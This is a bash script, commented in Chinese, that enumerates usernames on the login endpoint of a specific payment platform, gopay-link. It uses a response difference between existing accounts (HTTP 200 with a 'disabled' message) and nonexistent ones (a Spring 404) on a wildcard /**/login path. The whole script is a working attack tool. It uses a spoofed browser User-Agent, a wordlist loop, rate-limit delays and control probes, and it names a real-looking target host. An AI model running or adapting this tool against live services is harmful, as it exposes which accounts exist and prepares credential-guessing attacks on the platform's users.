#!/usr/bin/env bash
# gopay-link 通配登录 / **/login 用户名二态差分探测
# 原理：admin（或任意存在账号）→ HTTP 200 业务 JSON；不存在用户名 → Spring 默认 404 JSON
# 用法：
#   ./gopay_link_login_enum.sh https://api.gopay-link.com admin
#   ./gopay_link_login_enum.sh https://api.gopay-link.com names.txt
#   PATH_PREFIX=/api/admin ./gopay_link_login_enum.sh https://api.gopay-link.com names.txt
# 说明：任选路径前缀均可（/**/login 通配），默认 /api/admin/login。

set -u
B="${1:?usage: $0 <base_url> <user|names.txt>}"
ARG="${2:?usage: $0 <base_url> <user|names.txt>}"
PATH_PREFIX="${PATH_PREFIX:-/api/admin}"
URL="${B%/}${PATH_PREFIX}/login"
SLEEP="${SLEEP:-2}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36}"

probe() {
  local user="$1"
  # 关键：form-urlencoded + 只带 userName
  curl -sk --noproxy '*' -o /tmp/_gp_body.$$ -w '%{http_code}' \
    -X POST "$URL" \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -H "User-Agent: $UA" \
    --data-urlencode "userName=${user}" 2>/dev/null
}

classify() {
  local code="$1" body="$2"
  if [ "$code" = "200" ] && printf '%s' "$body" | grep -q '"success"'; then
    if printf '%s' "$body" | grep -Eq '已被禁用|has been disabled'; then
      echo "EXISTS_DISABLED"
    else
      echo "EXISTS_OTHER"
    fi
  elif [ "$code" = "404" ] && printf '%s' "$body" | grep -q '"status":404'; then
    echo "NOT_EXIST"
  else
    echo "UNKNOWN($code)"
  fi
}

run_one() {
  local user="$1" code body verdict
  code=$(probe "$user")
  body=$(cat /tmp/_gp_body.$$ 2>/dev/null)
  verdict=$(classify "$code" "$body")
  printf '%-24s HTTP=%-4s %s\n' "$user" "$code" "$verdict"
  [ "$verdict" = "UNKNOWN($code)" ] && printf '    body: %.200s\n' "$body"
  rm -f /tmp/_gp_body.$$
}

echo "[*] target: $URL"

if [ -f "$ARG" ]; then
  # 阴性对照先行：先证明 404 是正常返回而不是坏请求
  CTL="zz_notexist_$(date +%s)"
  echo "[*] negative control: $CTL"
  run_one "$CTL"
  echo "[*] warm-up: admin"
  run_one admin | tee /tmp/_gp_admin.$$
  echo "[*] enumerating $(wc -l < "$ARG") names, sleep ${SLEEP}s"
  while IFS= read -r u; do
    [ -z "$u" ] && continue
    run_one "$u"
    sleep "$SLEEP"
  done < "$ARG"
else
  echo "[*] alternating admin / control x5 (stability check)"
  for i in 1 2 3 4 5; do
    run_one admin
    sleep "$SLEEP"
    run_one "zz_notexist_${i}_$RANDOM"
    sleep "$SLEEP"
  done
fi

echo
echo "[*] 判据: EXISTS_DISABLED/EXISTS_OTHER=账号存在; NOT_EXIST=不存在; UNKNOWN=排除中间层后再判"
echo "[*] 通配确认: 换 PATH_PREFIX=/api/zzz 或 /api/foo/bar 重跑 admin，应得同一 EXISTS_DISABLED"